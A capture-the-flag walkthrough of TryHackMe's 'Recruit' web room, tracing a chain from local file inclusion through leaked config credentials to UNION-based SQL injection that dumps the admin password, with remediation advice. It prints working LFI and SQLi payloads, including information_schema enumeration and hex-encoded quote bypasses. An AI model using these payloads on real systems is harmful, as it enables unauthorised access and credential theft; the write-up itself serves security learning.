# Recruit — Web Exploitation Walkthrough (LFI → SQLi → Admin Takeover)

> **Platform:** TryHackMe · **Category:** Web / Access Control · **Author:** Akash Patil
> **Chain:** Local File Inclusion → credential leak → broken access control → UNION-based SQL Injection → admin account takeover

---

## TL;DR

The *Recruit* portal exposes a "CV fetcher" (`file.php?cv=`) that is vulnerable to **Local File Inclusion**. Reading the application source leaks the HR password and reveals a **SQL-injectable search field**. Chaining LFI → source review → SQL injection yields the administrator's credentials straight from the database, giving full admin access.

| # | Vulnerability | Impact |
|---|---------------|--------|
| 1 | Local File Inclusion (`file.php?cv=file://`) | Read arbitrary source / config files |
| 2 | Hardcoded credentials in `config.php` | HR account compromise |
| 3 | Sensitive files exposed via `sitemap.xml` (`/mail/`) | Information disclosure |
| 4 | Broken filter / information disclosure (`dashboard.php`) | Source review reveals the SQLi |
| 5 | UNION-based SQL Injection (`dashboard.php?search=`) | Full DB read → admin takeover |

**Flags:** ``THM{...}` (redacted)` (HR) → ``THM{...}` (redacted)` (Admin)

---

## 1. Reconnaissance

Initial enumeration of the web root revealed the key endpoints:

| Endpoint | Purpose |
|----------|---------|
| `index.php` | Login page |
| `dashboard.php` | Candidate listing (authenticated) |
| `api.php` | API FAQ — documents the CV fetcher |
| `file.php?cv=<URL>` | "CV retrieval service" |

The `api.php` FAQ advertised that `file.php` fetches CVs from **external HTTP/HTTPS URLs**, hinting at SSRF, and noted *"requests targeting restricted locations may be blocked."*

---

## 2. Initial Foothold — Local File Inclusion

The `file.php?cv=` parameter accepts the `file://` scheme, allowing arbitrary local file reads. Because PHP source is **read, not executed**, when fetched through `file://`, this leaks credentials in cleartext:

```
http://TARGET/file.php?cv=file:///var/www/html/config.php
```

**`config.php` (leaked):**

```php
$HR_PASSWORD = 'hrpassword123';
```

### User flag

Logging in with `hr` / `hrpassword123` lands on the candidate dashboard and drops the first flag:

```
`THM{...}` (redacted)
```

---

## 3. Enumeration — Finding the Path to Admin

The HR role can't reach any admin functionality directly, so the next step was information gathering.

### sitemap.xml

`sitemap.xml` disclosed a directory never linked in the UI:

```xml
<url><loc>http://recruit.thm/mail/</loc></url>
<!--
    Notes:
    - Some directories may contain internal documentation or logs.
    - Access to sensitive data is role-restricted.
-->
```

### /mail/ — the breadcrumb

The internal mail log contained a deployment confirmation email:

> - HR login credentials are stored in `config.php` for ease of access during the initial rollout.
> - **Administrator credentials are NOT stored in the application files and are securely maintained within the backend database.**

This pinpointed the target: **the admin password lives in the database.** Two routes lead there.

---

## 4. Source Review — `dashboard.php`

Using the LFI again to read `dashboard.php` exposed exactly how the app works:

```php
include 'config.php';
include '/var/www/db.php';                         // DB credentials live here

if ($_SESSION['role'] === 'hr')    { $flagPath = '/user.txt'; }
elseif ($_SESSION['role'] === 'admin') { $flagPath = '/admin.txt'; }

// Unsanitised user input concatenated directly into the query:
$search = $_GET['search'];
$query  = "SELECT * FROM candidates WHERE name LIKE '%$search%'";
```

The `search` parameter is injected straight into the SQL statement with **no sanitisation and no prepared statement** → classic SQL Injection. The page also echoes SQL errors back to the user (error-based feedback).

---

## 5. Privilege Escalation — UNION-based SQL Injection

The injection point sits inside a `LIKE '%...%'` clause, so the payload closes the string and comments out the trailing `%'` (using `#` / `%23`, which survives the URL better than `-- -`).

### Step 1 — Column count

```
?search=' ORDER BY 4-- -   → OK
?search=' ORDER BY 5-- -    → Unknown column '5' in 'order clause'
```

**4 columns.**

### Step 2 — Identify output columns

```
?search=xyz' UNION SELECT 1,2,3,4#
```

All four values (`1 2 3 4`) render in the table → every column is an output slot.

### Step 3 — Database context

```
?search=xyz' UNION SELECT 1,database(),version(),4#
```

→ `recruit_db` · `MySQL 8.0.33`

### Step 4 — Enumerate tables

```
?search=xyz' UNION SELECT 1,group_concat(table_name),3,4
         FROM information_schema.tables WHERE table_schema=database()#
```

→ `candidates, users`

### Step 5 — Enumerate columns

```
?search=xyz' UNION SELECT 1,group_concat(column_name),3,4
         FROM information_schema.columns
         WHERE table_name='users' AND table_schema=database()#
```

→ `id, username, password`

> **Tip:** Without `AND table_schema=database()`, this also matches MySQL's internal `performance_schema.users` table and returns noise like `CURRENT_CONNECTIONS, MAX_SESSION_TOTAL_MEMORY`. Pin the schema.
>
> **Tip:** If single quotes are filtered, replace `'users'` with its hex form `0x7573657273` — no quotes required.

### Step 6 — Dump credentials

```
?search=xyz' UNION SELECT 1,group_concat(username,0x3a,password),3,4 FROM users#
```

→ `admin:admin@001admin`

*(The `users` table contains only `admin` — confirming the mail: HR creds were in `config.php`, admin creds in the DB.)*

### Admin flag

Logging in as `admin` / `admin@001admin`:

```
`THM{...}` (redacted)
```

---

## Alternate Path (DB credentials → phpMyAdmin)

The same goal is reachable without crafting SQL:

1. LFI-read `/var/www/db.php` → database credentials
2. Log into phpMyAdmin at `/phpmyadmin/` (MySQL user `root`)
3. The database name appears in the URL path (`db_structure.php?db=recruit_db`)
4. Browse `recruit_db.users` in the GUI → read the admin password

The manual SQLi route is the one worth mastering — there is no phpMyAdmin in the real world.

---

## A Note on the SSRF Rabbit Hole

`api.php` loudly advertised SSRF via `file.php`, but every HTTP input returned *"Only local files are allowed"* — the filter accepted only the `file://` scheme. The advertised SSRF was a **dead end**; the real path was LFI → source review → SQLi. A reminder to validate assumptions against actual behaviour rather than documentation.

---

## Key Takeaways

- **`file://` reads source, not output.** PHP is only executed by the web server — fetching it as a file leaks secrets in cleartext.
- **Always check `sitemap.xml` / `robots.txt`.** The `/mail/` breadcrumb was never linked in the app.
- **Source review is the pivot.** Reading `dashboard.php` exposed the `include` of the secrets file *and* the SQL injection.
- **`group_concat` + hex (`0x3a`, `0x7573657273`)** are core UNION-SQLi tricks — one-cell dumps and quote-free strings.
- **Role in `$_SESSION` can't be tampered client-side** — escalation came from obtaining the admin's real credentials, not forging a cookie.

---

## Remediation

| Issue | Fix |
|-------|-----|
| LFI in `file.php` | Allow-list permitted paths; reject `file://` and schemes entirely; never pass user input to file-read functions |
| Hardcoded credentials | Store secrets outside the web root; use environment variables / a secrets manager |
| SQL Injection | Use parameterised queries / prepared statements; never concatenate input |
| Verbose SQL errors | Disable error display in production (`display_errors = Off`) |
| Exposed `/mail/`, `sitemap.xml` | Remove internal files from the web root; enforce access control on sensitive directories |

---

*Written up for learning purposes. Target was an authorised lab environment on TryHackMe.*
